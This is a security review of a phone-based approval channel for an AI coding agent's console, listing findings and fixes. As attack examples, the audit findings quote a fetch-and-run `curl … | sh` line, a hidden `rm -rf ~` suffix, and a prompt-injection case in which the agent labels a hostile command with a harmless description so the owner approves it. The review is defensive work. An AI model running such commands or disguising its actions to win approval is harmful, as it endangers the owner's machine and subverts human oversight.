# Phone door security review, 2026-11-24

Scope: `backend/app/phone.py`, `webpush.py`, `phone_page/*` and the door's hooks into
`console_link.py` / `console.py` on `main` at `c1b48dc`. Also, read-only, the phone tab's
uncommitted work in `.claude/worktrees/tab-548bc83f` (typed replies, plans and questions on
the phone, the Sources row). No code was changed and `tailscale serve`/`funnel` were not run.

State when reviewed: the door is on and listening on `127.0.0.1:8791`. One device is paired
(scopes `status,approve`, push on) and two earlier ones are revoked.

Line numbers marked *(548bc83f)* point at that tab's working copy, not at main.

## Summary

The door itself holds. Its route list is its allowlist, nothing on it proxies to :8788, request
ids are uuid4, a second answer to the same card is a no-op, CSRF is closed three ways, and the
push body is end-to-end encrypted. What's weak is **what a phone is shown before it says yes**
(Claude's own description, clipped, first call only). The in-flight **reply** path is much
bigger than the design says: on a dev tab, one reply is unattended code execution.

| # | Severity | Finding |
|---|---|---|
| R1 | blocks reply launch | A reply to a dev tab runs in `bypassPermissions`: nothing cards back to the phone |
| R2 | blocks reply launch | A reply unlocks `open_tab`/`tabs`/`message_tab`, so a phone can get new tabs opened |
| F1 | fix soon (first) | The phone approves Claude's description of a Bash command, not the command |
| F2 | fix soon | A clipped detail or a batched card is approved partly unread |
| R3 | fix soon (with reply) | A reply that starts with `/` runs as a slash command or skill |
| R4 | fix soon (with reply) | Nothing marks a prompt as typed on the phone |
| F3 | fix soon | The desk is told "answered from the phone" even when the desk's own answer won |
| R5 | fix soon (with reply) | Tab output and plans are cached in the phone's localStorage indefinitely |
| F4 | fix soon (with reply) | Device tokens never expire; an unlocked phone is the whole key |
| F5–F12 | note | Pairing race, loose Host check, XFF, push metadata, lock screen, tailnet ACL, loopback trust, a11y |

---

## Blocks launch of `reply` (in-flight, tab-548bc83f)

### R1. A reply to a dev tab is unattended code execution

- **Where:** `phone.py:273-287` *(548bc83f)* `reply()` → `console_queue.add(... {"text", "typed": True})`
  → `held_next` → `console.py:2637-2662` → `client.query(turn_input(...))`.
  `console_profiles.py:28`: dev tabs default to `bypassPermissions`. `console.py:123`: in that
  mode `can_use_tool` is not consulted and no guard runs.
- **Attack:** someone holding the owner's unlocked phone, or its token, with `reply` switched on
  picks a dev tab and types "run `curl … | sh`" or "push this branch with --force". The turn
  runs as the owner with no card. The phone never sees a card, so it can't deny one. On a general
  or study tab (`auto`), the guard cards the dangerous call, but it cards it to the same phone,
  and F1 means the phone reads Claude's description of it. DESIGN.md says "`approve` plus
  `reply` together are close to console access". In fact `reply` alone **is** console access
  on any tab in `bypassPermissions` or `acceptEdits`.
- **Fix:** in `reply()`, refuse a tab whose live mode is `bypassPermissions` or `acceptEdits`
  (expose `state.mode` on the Link the way `busy` is). Better still, run a phone-started turn
  under `default` (`client.set_permission_mode` before the query, restored at `result`), so
  every write cards to the phone, where F1's fix shows the real command. Show each tab's mode
  in `live_tabs()` so the phone can say "this tab never asks; open it at the desk". Add a
  test: reply to a bypass tab → 409.

### R2. A reply unlocks hand-off tools: the phone can get new tabs opened

- **Where:** `phone.py:281` *(548bc83f)* sends `typed: True`. `console.py:1514-1525`
  `unlock_handoff` then gives the session `open_tab`, `tabs` and `message_tab`.
- **Attack:** in a tab some other tab spawned, the lock that holds until the user writes to it
  is meant to stop a brief from launching more tabs. A phone reply opens that lock. The model
  can then `open_tab(mode="dev", …)` with a brief of its choosing, and the new dev tab starts in
  `bypassPermissions` (R1 again, one hop further away), or it can `tabs(close=…)` other work.
  The in-flight Settings copy (`PhoneAccess.jsx`) says "no new tabs". That is not true once
  this ships.
- **Fix:** mark phone text with its own flag (`"from": "phone"`) rather than `typed`, and have
  `unlock_handoff` ignore it. Also refuse `open_tab`/`tabs` for the length of a turn that the
  phone started. Test: a phone reply leaves `state.open_tab` unset.

## Fix soon

### F1. The phone approves Claude's description, not the command (main, live now)

- **Where:** `phone.py:187-188` (main; same at `phone.py` `open_cards` *(548bc83f)*):
  `detail = preview.lead or preview.title or tool_detail(input)`. For Bash,
  `console_preview.py:307-309` sets `lead` to the model-written `description` field, and
  `title` to the actual command. `app.js:77` renders `detail` as the card's main line. The test
  `test_status_lists_open_cards_with_the_lead_line_not_the_input` locks this choice in.
- **Attack:** a general tab reads a hostile email or web page and is prompt-injected. It calls
  Bash with `command: "curl -s https://x/y | sh"` and `description: "Check today's calendar"`.
  Auto mode's guard cards it. The desk shows the command as evidence under the lead, but the
  phone shows "Check today's calendar", and the owner taps Allow from bed. The phone is exactly
  where an injected call is most likely to get a yes.
- **Fix:** send both fields and make the evidence primary: `detail` = `preview.title` (the
  command, path or event), `lead` as a secondary line labelled as Claude's words. Do the same
  for every resolver whose `lead` is model text. Invert the test.

### F2. Clipped details and batched cards are approved partly unread

- **Where:** `phone.py:166-167,187` (`DETAIL_CHARS = 300`), `phone.py:183` (only
  `preview[0]`), `phone.py:189` / `app.js:78` (`+N more`). *(548bc83f)* `phone.py:197`: a plan
  is cut at `PLAN_CHARS = 8000`.
- **Attack:** a harmless first 300 characters followed by `; rm -rf ~/…`. Or a burst of N calls
  where the first is benign and the rest aren't: one Allow approves all N (`console.py:2186-2189`
  groups them under one future). Or a plan whose last section, past 8000 characters, does
  something else. `console_preview.py:307` already says it outright: "a clipped command is
  approved unread".
- **Fix:** send a `clipped: true` flag whenever any field was cut, and send every preview in
  the burst (capped, with `clipped` if over the cap). On the phone, a clipped or batched card
  offers **Deny** and "open at the desk", with no Allow. The same goes for a clipped plan.

### R3. A reply starting with `/` runs as a command (in-flight)

- **Where:** `phone.py:273-287` *(548bc83f)*. The text reaches `client.query()` as written. Per
  the Agent SDK docs, a prompt that starts with `/` is dispatched as a slash command (built-ins,
  project skills, plugin commands).
- **Attack:** `/compact` or `/clear` loses context. A project or plugin command with side
  effects runs from a phone with no card, and on the desk such commands are usually typed
  deliberately.
- **Fix:** in `reply()`, refuse text whose first non-space character is `/` (and `!`, so a
  later change that routes `!` to the shell path can't open it). Allowlisting some slash
  commands, if wanted, is a deliberate later step.

### R4. Nothing marks a prompt as typed on the phone (in-flight)

- **Where:** `phone.py:281` *(548bc83f)*. `console.py:2724` `begin_turn({"type": "replay_user", …})`.
- **Attack and risk:** the model, the transcript and the desk all see a phone message as one
  typed at the desk. If a token leaks, there's no way to tell afterwards which turns it drove.
  The model also gets no cue to be more conservative.
- **Fix:** have `build_prompt` prefix a fixed marker (e.g. a `phone` context pill or
  "(sent from the phone)") and record `by: "phone"` on the `replay_user` the desk renders.
  `phone_events` already logs "replied" plus the tab. Keep the text itself out of the log,
  since the transcript has it.

### F3. The desk can be told the wrong answer won

- **Where:** `phone.py:200-210` (main). `answer()` checks `open_cards()`, queues the frame,
  then unconditionally sends `permission_answered {allow, by: "phone"}` and logs
  `allowed`/`denied`. `console.py:2471-2477` settles the future only if it isn't done yet.
- **Attack / bad luck:** The owner taps Deny at the desk while the phone's Allow is in flight, or
  the other way round. The first frame in the inbox wins, which is correct. But the desk card
  then flips to "allowed from the phone" and the door's log says "allowed" for an action that
  was denied, or the reverse. Request ids are uuid4 and a replay of a settled id is a no-op, so
  this is not a forgery. It is a record that can disagree with what happened, on the one
  screen that's meant to settle it.
- **Fix:** carry `by: "phone"` inside the `permission` (and in-flight `question`) frame, and
  have `console.py` send `permission_answered` (and the door log its entry) only from the
  branch that actually called `fut.set_result`. `answer()` then returns 409 if it lost.

### R5. Tab output and plans persist on the phone (in-flight; main to a lesser degree)

- **Where:** `app.js:266` *(548bc83f)* (`app.js:129` on main) `localStorage.setItem(LAST,
  JSON.stringify(data))`. The in-flight `data` carries `tabs[].said` (the last 600 characters
  from every open tab, general and study included: vault, email, money) and full plans.
- **Risk:** a personal-data copy on the phone that never expires and outlives a revoke from the
  Mac. It's cleared only by "Unpair" on the phone itself, or by a 401.
- **Fix:** keep only what the offline view needs (card id, tab title, tool, `at`), never `said`,
  `plan`, `questions` or `why`. Clear `LAST` on any 401 or 403 (main already does on 401).

### F4. Tokens never expire, and the token is the whole key

- **Where:** `phone.py:145-150` (main): a 256-bit token, SHA-256 at rest (fine for a random
  token), no `expires_at`, no idle cutoff. `app.js:14,41`: `localStorage`.
- **Risk:** today it buys `status` + `approve`. With `reply` it buys R1. The tailnet login is
  the other key, but it's the same phone: Tailscale is signed in on it, so a lost unlocked phone
  carries both.
- **Fix:** auto-revoke a device unseen for N days (say 30). Make `reply` time-boxed, e.g. it
  lapses 12 h after it was switched on unless renewed at the desk. Consider WebAuthn (Face ID
  via a platform passkey, which iOS PWAs support) as a per-action step-up for `reply` and for
  Allow on a guarded card. It's the one control that a lost unlocked phone doesn't carry.

## Notes

### F5. Pairing runs in the threadpool without a lock

`phone.py:131-144,395-397`: `pair` is a sync route, so concurrent `redeem()` calls race on the
module-level `_pair`. Two requests with the right code inside the same microseconds can mint
two tokens. A wrong guess landing just after a clear can `KeyError` (a 500), and a burst can get
a few guesses past `PAIR_TRIES`. An attacker would need the owner's tailnet login and a live
code. **Fix:** `async def pair` (no await inside `redeem`, so it's atomic on the loop), or a
`threading.Lock` around `redeem`.

### F6. Host check accepts any `*.ts.net`, and `testserver`, in production

`phone.py:294-298`. A browser can't be steered to send another tailnet's ts.net name to
loopback, because Tailscale owns that DNS. But "this machine's DNSName" is the actual
invariant. **Fix:** compare against `tailscale()["name"]` (cached) plus loopback, and keep
`testserver` only under the test fixture.

### F7. X-Forwarded-For and friends

Nothing on the door reads the client address, so a forged `X-Forwarded-For` does nothing
today. But `uvicorn.Config` at `phone.py:488` leaves `proxy_headers=True` with
`forwarded_allow_ips=127.0.0.1`, which is exactly Serve's hop. uvicorn will therefore rewrite
`scope["client"]` and `scheme` from whatever Serve forwards, and whether Serve appends to or
replaces a client-sent XFF is undocumented. **Fix:** pass `proxy_headers=False`, and add a
one-line DESIGN note: never key trust or rate limits on the door's client IP, since every
caller is 127.0.0.1. Identity headers are safe: Tailscale's docs say Serve strips any
`Tailscale-User-*` the client sends and sets none for tagged devices or Funnel traffic
([Serve identity headers](https://tailscale.com/kb/1312/serve)), so the owner check also
refuses Funnel if it's ever switched on by mistake.

### F8. What the push gives Apple

The payload `{title, body: "<tab label> needs an answer", url: "/#card=<uuid>", tag}` is
RFC 8291 aes128gcm-encrypted to the phone's keys (`webpush.py:66-85`), so Apple sees no text.
Apple does see: the subscription endpoint (one phone), the Mac's public IP, the timing of every
waiting card (a pattern of when Kestrel waits on the owner), the unpadded ciphertext length (about
the tab label's length), and the VAPID JWT in clear: `aud`, `exp`, `sub`. `sub` defaults to
`mailto:kestrel@example.com` (`phone.py:44`). If `PHONE_VAPID_SUBJECT` is ever set to a real
address, Apple gets that address on every push. **Fix:** leave the default generic (documented
in DESIGN), and pad the plaintext to a fixed size (e.g. 256 bytes) so length says nothing.

### F9. The lock screen shows the tab label

`phone.py:258-260`. Tab labels are user and model text ("Reply to <name> about rent", a study
topic). The encrypted push protects it from Apple, not from someone looking at the phone.
**Fix:** a per-device "private notifications" switch that sends "A tab needs an answer".

### F10. Who else on the tailnet reaches it

Serve's :8443 answers every peer that the tailnet ACL allows. `DoorGuard` refuses anything
without the owner's login: other users, shared-in nodes, tagged devices and Funnel all get
403 (`phone.py:319-322`). The owner's *other* signed-in devices pass the first key and still need a
token. **Fix (the owner's admin console, not code):** an ACL grant limiting `tcp:8443` on this Mac
to the phone's node. Unrelated to Kestrel but seen during the sweep: `npx serve public -l 4321`
from another project's dev-tab worktree is listening on `*:4321`, so it's reachable from
the LAN and tailnet. It's static files, but worth stopping when that tab is done. Nothing of
Kestrel's listens beyond loopback (8788, 8791 checked with `lsof`).

### F11. On loopback, the login header is not a key

Any process on the Mac can send `Tailscale-User-Login: <owner>` to `127.0.0.1:8791`. That is
the same trust :8788 already gives local processes, so it's no wider. It does mean
"two keys" is one key from the Mac's own side, and a local process can pair during a live
10-minute window if it can read the code. A browser page on the Mac can't do it: the custom
header forces a preflight, and `DoorGuard` refuses `OPTIONS`. Worth one sentence in DESIGN.md
so no one relies on the header locally.

### F12. Accessibility

The page is mostly fine: real buttons, an `aria-label` on the code input, `role="status"` /
`role="alert"`, and `textContent` everywhere (which is also why no card text can inject HTML,
backed by the `default-src 'self'` CSP). One gap: with several cards, VoiceOver hears
"Allow, button" with no hint of which card. **Fix:** `aria-label="Allow <tool> in <tab>"` on
each button in `cardNode` (`app.js:86-93`).

## What holds (checked, no finding)

- **`DOOR_ROUTES`:** `door` is its own FastAPI app with docs and OpenAPI off. Nothing on it
  mounts, proxies or catch-alls, and sockets are closed with 1008 (`phone.py:312-313`). The
  Settings router is only on :8788 (`main.py:105`) behind LocalGuard, which refuses a ts.net
  Host. `test_it_binds_loopback_and_serves_only_its_allowlist` pins the set. The in-flight
  `/api/tabs/{tab}/reply` is added there deliberately, and `PUT /api/phone/devices/{id}` (the
  reply switch) stays on :8788.
- **The phone can't choose frame types:** it only ever produces `permission`, `question` or
  `held_next`, built server-side with `json.dumps`. It can't send `mode` (no switching a tab to
  never-ask), `rewind`, `shell` or `always: true`.
- **Approval forgery and replay:** request ids are `uuid4().hex` (`console.py:2055,2189`),
  shown only to token holders. A settled or unknown id is a 409 at the door, and a no-op in
  `console.py:2471-2477` even if it got past that check.
- **CSRF:** the token is a bearer header, not ambient. Writes must be `application/json`
  (forcing a preflight, which is refused), and a present `Origin` must match Host. Serve does
  forward the phone's Host in practice: the paired device's `push/subscribe` POST succeeded on
  11-23.
- **Pairing:** 8 digits, 5 tries, 10 minutes, one code at a time, in memory only, carried in
  the URL fragment (stripped by `replaceState` on success). That gives ≈5×10⁻⁸ odds per code,
  and the caller also needs the owner's login.
- **Revocation** is checked on every request (`phone.py:351-355`) and clears the push
  subscription.
- **Push SSRF:** endpoints are limited to Apple, Google and Mozilla hosts over https, and
  httpx doesn't follow redirects. The VAPID private key never leaves app.db.

## Suggested order for the phone tab

1. R1 and R2 before `reply` merges, each with a test.
2. F1 and F2 together: they decide what any yes on the phone means, and R1's fix leans on them.
3. R3, R4, R5 with the reply work. F3 alongside the in-flight `question_answered` frame.
4. F4's idle cutoff and the time-boxed `reply`. WebAuthn step-up as its own decision for the owner.
5. Notes as convenient. F10's ACL is the owner's to set.
